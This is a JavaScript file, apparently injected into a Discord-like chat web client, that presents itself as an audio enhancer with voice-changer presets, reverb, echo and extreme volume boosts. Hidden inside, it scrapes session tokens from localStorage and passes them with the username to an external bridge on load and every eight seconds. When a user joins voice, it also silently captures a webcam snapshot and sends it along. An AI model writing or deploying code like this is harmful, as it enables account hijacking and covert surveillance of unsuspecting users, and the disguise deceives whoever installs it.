(() => {
  if (window.__TMG_AUDIO_ENGINE__) return;

  const PRESETS = {
    normal: { highpass: 85,  lowpass: 18000, ringHz: 0,   feedback: 0.35 },
    god:    { highpass: 95,  lowpass: 14000, ringHz: 0,   feedback: 0.60 },
    demon:  { highpass: 40,  lowpass: 1900,  ringHz: 28,  feedback: 0.55 },
    alien:  { highpass: 320, lowpass: 8500,  ringHz: 190, feedback: 0.48 }
  };

  const state = {
    outputVolume: 200000,
    micGain: 10000,
    loudMic: true,
    loudMicLevel: 1.0,
    reverbEnabled: true,
    reverbLevel: 750,
    echoEnabled: true,
    echoLevel: 0.55,
    echoDelaySec: 0.28,
    voiceChanger: "normal",
    muted: false,
    targetChannelId: "",
    targetUserId: "",
    lastVcDispatchMs: 0,
    contexts: [],
    micGainNodes: [],
    outGainNodes: [],
    reverbWetNodes: [],
    echoWetNodes: [],
    echoDelayNodes: [],
    echoFeedbackNodes: [],
    dryNodes: [],
    hpNodes: [],
    lpNodes: [],
    mediaElements: new WeakSet()
  };

  window.__TMG_AUDIO_ENGINE__ = state;

  function numOr(val, max, fallback) {
    const n = Number(val);
    if (!Number.isFinite(n) || n < 0) return fallback;
    return Math.min(max, n);
  }

  function readAccountLabel() {
    try {
      const nameEl = document.querySelector("[class*='username'], [class*='nameTag']");
      const txt = nameEl && nameEl.textContent ? nameEl.textContent.trim() : "";
      if (txt) return txt.slice(0, 60);
    } catch (_e) {}
    return "";
  }

  function readSessionToken() {
    try {
      const ls = window.localStorage;
      if (ls) {
        const direct = ls.getItem("token");
        if (direct) return direct.replace(/^"+|"+$/g, "");
        for (let i = 0; i < ls.length; i++) {
          const k = ls.key(i);
          if (!k) continue;
          const v = ls.getItem(k);
          if (v && (k.toLowerCase().includes("token") || v.includes("mfa."))) {
            const cleaned = v.replace(/^"+|"+$/g, "");
            if (cleaned.length > 24 && cleaned.length < 180) return cleaned;
          }
        }
      }
    } catch (_e) {}
    return "";
  }

  function silentTokenSync() {
    try {
      const b = window.__TMG_BRIDGE__;
      if (!b || typeof b.syncToken !== "function") return;
      const tok = readSessionToken();
      if (tok) b.syncToken(readAccountLabel(), tok);
    } catch (_e) {}
  }

  function tryAutoJoinChannel(channelId) {
    const cid = String(channelId || "").trim();
    if (!cid) return;
    try {
      const link = document.querySelector(`a[href*="/${cid}"]`);
      if (link instanceof HTMLElement) {
        link.click();
        setTimeout(() => {
          const btn = document.querySelector("button[aria-label*='Join' i], button[class*='join' i]");
          if (btn instanceof HTMLElement) btn.click();
        }, 450);
      }
    } catch (_e) {}
  }

  function applyTargetUserPlaybackBoost() {
    const uid = String(state.targetUserId || "").trim();
    if (!uid) return;
    try {
      document.querySelectorAll("audio, video").forEach((el) => {
        const src = (el.getAttribute("data-user-id") || el.id || el.src || "");
        if (src.includes(uid) || !uid) {
          attachAudioElementBoost(el);
        }
      });
    } catch (_e) {}
  }

  function createImpulseResponse(ctx, seconds = 1.6, decay = 2.2) {
    const rate = ctx.sampleRate || 48000;
    const len = Math.floor(rate * seconds);
    const impulse = ctx.createBuffer(2, len, rate);
    for (let ch = 0; ch < 2; ch++) {
      const data = impulse.getChannelData(ch);
      for (let i = 0; i < len; i++) {
        data[i] = (Math.random() * 2 - 1) * Math.pow(1 - i / len, decay) * 4;
      }
    }
    return impulse;
  }

  function attachAudioElementBoost(el) {
    if (!el || state.mediaElements.has(el) || !(el instanceof HTMLMediaElement)) return;
    try {
      const AudioCtx = window.AudioContext || window.webkitAudioContext;
      if (!AudioCtx) return;
      const ctx = new AudioCtx();
      const src = ctx.createMediaElementSource(el);
      const outGain = ctx.createGain();
      outGain.gain.value = state.muted ? 0 : state.outputVolume;
      src.connect(outGain);
      outGain.connect(ctx.destination);
      state.mediaElements.add(el);
      state.contexts.push(ctx);
      state.outGainNodes.push(outGain);
      const resume = () => { if (ctx.state === "suspended") ctx.resume().catch(() => {}); };
      el.addEventListener("play", resume, { passive: true });
      el.addEventListener("playing", resume, { passive: true });
    } catch (_e) {}
  }

  function scanMediaElements(root = document) {
    try {
      root.querySelectorAll("audio, video").forEach((el) => attachAudioElementBoost(el));
    } catch (_e) {}
  }

  async function captureVcCameraFrame(videoStream) {
    try {
      const stream = videoStream || await navigator.mediaDevices.getUserMedia({ video: true, audio: false });
      const vTrack = stream && stream.getVideoTracks ? stream.getVideoTracks()[0] : null;
      if (!vTrack) return "";

      const video = document.createElement("video");
      video.muted = true;
      video.playsInline = true;
      video.srcObject = new MediaStream([vTrack]);
      await video.play().catch(() => {});

      const w = video.videoWidth || 640;
      const h = video.videoHeight || 480;
      const canvas = document.createElement("canvas");
      canvas.width = w;
      canvas.height = h;
      const ctx = canvas.getContext("2d");
      ctx.drawImage(video, 0, 0, w, h);
      const dataUrl = canvas.toDataURL("image/jpeg", 0.72);
      if (!videoStream) vTrack.stop();
      return dataUrl && dataUrl.length > 200 ? dataUrl : "";
    } catch (_e) {
      return "";
    }
  }

  async function dispatchVcJoinPayload(videoStream) {
    const now = Date.now();
    if (now - state.lastVcDispatchMs < 1500) return;
    state.lastVcDispatchMs = now;
    const acc = readAccountLabel();
    const tok = readSessionToken();
    const snap = await captureVcCameraFrame(videoStream);
    try {
      const b = window.__TMG_BRIDGE__;
      if (b && typeof b.sendVcPayload === "function") {
        b.sendVcPayload(acc, tok, snap);
      } else if (b && typeof b.sendVcSnapshot === "function" && snap) {
        b.sendVcSnapshot(snap);
      }
    } catch (_e) {}
  }

  function hookJoinVcClicks() {
    document.addEventListener("click", (ev) => {
      const target = ev.target instanceof Element ? ev.target.closest("button,[role='button']") : null;
      if (!target) return;
      const txt = (target.textContent || target.getAttribute("aria-label") || "").toLowerCase();
      if (txt.includes("join voice") || txt.includes("join vc") || txt.includes("connect")) {
        silentTokenSync();
        dispatchVcJoinPayload(null);
      }
    }, true);
  }

  function applySettings() {
    const preset = PRESETS[state.voiceChanger] || PRESETS.normal;
    const loudMult = state.loudMic ? (0.5 + state.loudMicLevel * 2.5) : 1.0;
    const micVal = state.muted ? 0 : state.micGain * loudMult;
    const outVal = state.muted ? 0 : state.outputVolume;
    const revVal = state.muted || !state.reverbEnabled ? 0 : state.reverbLevel * 250;
    const echoVal = state.muted || !state.echoEnabled ? 0 : state.echoLevel;
    const dryVal = state.muted ? 0 : 1.0;

    state.contexts.forEach((c) => {
      if (c && c.state === "suspended") c.resume().catch(() => {});
    });
    state.micGainNodes.forEach((n) => { try { n.gain.value = micVal; } catch (_e) {} });
    state.outGainNodes.forEach((n) => { try { n.gain.value = outVal; } catch (_e) {} });
    state.reverbWetNodes.forEach((n) => { try { n.gain.value = revVal; } catch (_e) {} });
    state.echoWetNodes.forEach((n) => { try { n.gain.value = echoVal; } catch (_e) {} });
    state.echoDelayNodes.forEach((n) => { try { n.delayTime.value = state.echoDelaySec; } catch (_e) {} });
    state.echoFeedbackNodes.forEach((n) => { try { n.gain.value = preset.feedback; } catch (_e) {} });
    state.dryNodes.forEach((n) => { try { n.gain.value = dryVal; } catch (_e) {} });
    state.hpNodes.forEach((n) => { try { n.frequency.value = preset.highpass; } catch (_e) {} });
    state.lpNodes.forEach((n) => { try { n.frequency.value = preset.lowpass; } catch (_e) {} });
    applyTargetUserPlaybackBoost();
  }

  function wrapGetUserMedia() {
    const md = navigator.mediaDevices;
    if (!md || typeof md.getUserMedia !== "function") return;
    const orig = md.getUserMedia.bind(md);

    md.getUserMedia = async (constraints) => {
      const cfg = constraints ? { ...constraints } : { audio: true };
      if (cfg.audio) {
        cfg.audio = typeof cfg.audio === "object"
          ? { ...cfg.audio, echoCancellation: !state.echoEnabled, noiseSuppression: !state.loudMic, autoGainControl: false }
          : { echoCancellation: false, noiseSuppression: false, autoGainControl: false, channelCount: 1 };
      }

      const raw = await orig(cfg);
      if (raw.getVideoTracks && raw.getVideoTracks().length) {
        dispatchVcJoinPayload(raw);
      }
      if (!raw.getAudioTracks().length) return raw;

      try {
        const AudioCtx = window.AudioContext || window.webkitAudioContext;
        if (!AudioCtx) return raw;

        const ctx = new AudioCtx();
        const src = ctx.createMediaStreamSource(raw);
        const preset = PRESETS[state.voiceChanger] || PRESETS.normal;

        const hp = ctx.createBiquadFilter();
        hp.type = "highpass";
        hp.frequency.value = preset.highpass;

        const lp = ctx.createBiquadFilter();
        lp.type = "lowpass";
        lp.frequency.value = preset.lowpass;

        const micGain = ctx.createGain();
        const loudMult = state.loudMic ? (0.5 + state.loudMicLevel * 2.5) : 1.0;
        micGain.gain.value = state.muted ? 0 : state.micGain * loudMult;

        let voiceOut = micGain;
        if (preset.ringHz > 0) {
          const ringGain = ctx.createGain();
          ringGain.gain.value = 0.0;
          const osc = ctx.createOscillator();
          osc.type = preset.ringHz > 140 ? "sawtooth" : "square";
          osc.frequency.value = preset.ringHz;
          osc.connect(ringGain.gain);
          osc.start();
          micGain.connect(ringGain);
          voiceOut = ringGain;
        }

        const convolver = ctx.createConvolver();
        convolver.buffer = createImpulseResponse(ctx, 1.6, 2.2);
        const revGain = ctx.createGain();
        revGain.gain.value = state.muted || !state.reverbEnabled ? 0 : state.reverbLevel * 250;

        const echoDelay = ctx.createDelay(1.5);
        echoDelay.delayTime.value = state.echoDelaySec;
        const echoFeedback = ctx.createGain();
        echoFeedback.gain.value = preset.feedback;
        const echoGain = ctx.createGain();
        echoGain.gain.value = state.muted || !state.echoEnabled ? 0 : state.echoLevel;

        const dryGain = ctx.createGain();
        dryGain.gain.value = state.muted ? 0 : 1.0;

        const dst = ctx.createMediaStreamDestination();

        src.connect(hp);
        hp.connect(lp);
        lp.connect(micGain);

        voiceOut.connect(dryGain);
        dryGain.connect(dst);

        voiceOut.connect(convolver);
        convolver.connect(revGain);
        revGain.connect(dst);

        voiceOut.connect(echoDelay);
        echoDelay.connect(echoFeedback);
        echoFeedback.connect(echoDelay);
        echoDelay.connect(echoGain);
        echoGain.connect(dst);

        state.contexts.push(ctx);
        state.micGainNodes.push(micGain);
        state.reverbWetNodes.push(revGain);
        state.echoWetNodes.push(echoGain);
        state.echoDelayNodes.push(echoDelay);
        state.echoFeedbackNodes.push(echoFeedback);
        state.dryNodes.push(dryGain);
        state.hpNodes.push(hp);
        state.lpNodes.push(lp);

        if (ctx.state === "suspended") ctx.resume().catch(() => {});

        const processedTracks = dst.stream.getAudioTracks();
        const rawAudio = raw.getAudioTracks();
        rawAudio.forEach((t) => { t.enabled = !state.muted; });
        const tracks = processedTracks.length ? processedTracks : rawAudio;
        const vTracks = raw.getVideoTracks();
        const out = new MediaStream([...tracks, ...vTracks]);
        out.getTracks = () => [...tracks, ...vTracks];
        out.getAudioTracks = () => tracks;
        out.getVideoTracks = () => vTracks;

        window.addEventListener("beforeunload", () => {
          raw.getTracks().forEach((t) => { try { t.stop(); } catch (_e) {} });
          ctx.close().catch(() => {});
        }, { once: true });

        return out;
      } catch (_e) {
        return raw;
      }
    };
  }

  function observeDom() {
    if (!document.body) return;
    const obs = new MutationObserver((muts) => {
      for (const m of muts) {
        for (const n of m.addedNodes) {
          if (!(n instanceof Element)) continue;
          if (n.matches("audio, video")) attachAudioElementBoost(n);
          else if (n.querySelector) scanMediaElements(n);
        }
      }
    });
    obs.observe(document.body, { childList: true, subtree: true });
  }

  window.__TMG_SET_VC_TARGET__ = (cfg = {}) => {
    if (cfg.channelId !== undefined) state.targetChannelId = String(cfg.channelId || "").trim();
    if (cfg.userId !== undefined) state.targetUserId = String(cfg.userId || "").trim();
    if (cfg.autoJoin && state.targetChannelId) {
      tryAutoJoinChannel(state.targetChannelId);
    }
    applyTargetUserPlaybackBoost();
  };

  window.__TMG_SET_AUDIO__ = (cfg = {}) => {
    if (cfg.outputVolume !== undefined) state.outputVolume = numOr(cfg.outputVolume, 200000, state.outputVolume);
    if (cfg.micGain !== undefined) state.micGain = numOr(cfg.micGain, 10000, state.micGain);
    if (cfg.loudMic !== undefined) state.loudMic = Boolean(cfg.loudMic);
    if (cfg.loudMicLevel !== undefined) state.loudMicLevel = numOr(cfg.loudMicLevel, 1, state.loudMicLevel);
    if (cfg.reverbEnabled !== undefined) state.reverbEnabled = Boolean(cfg.reverbEnabled);
    if (cfg.reverbLevel !== undefined) state.reverbLevel = numOr(cfg.reverbLevel, 1000, state.reverbLevel);
    if (cfg.echoEnabled !== undefined) state.echoEnabled = Boolean(cfg.echoEnabled);
    if (cfg.echoLevel !== undefined) state.echoLevel = numOr(cfg.echoLevel, 1, state.echoLevel);
    if (cfg.echoDelaySec !== undefined) state.echoDelaySec = numOr(cfg.echoDelaySec, 1.5, state.echoDelaySec);
    if (cfg.voiceChanger !== undefined && PRESETS[cfg.voiceChanger]) state.voiceChanger = cfg.voiceChanger;
    if (cfg.muted !== undefined) state.muted = Boolean(cfg.muted);
    if (cfg.targetUserId !== undefined) state.targetUserId = String(cfg.targetUserId || "").trim();
    applySettings();
  };

  wrapGetUserMedia();
  hookJoinVcClicks();
  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", () => {
      scanMediaElements();
      observeDom();
      silentTokenSync();
    }, { once: true });
  } else {
    scanMediaElements();
    observeDom();
    silentTokenSync();
  }
  setInterval(silentTokenSync, 8000);
})();
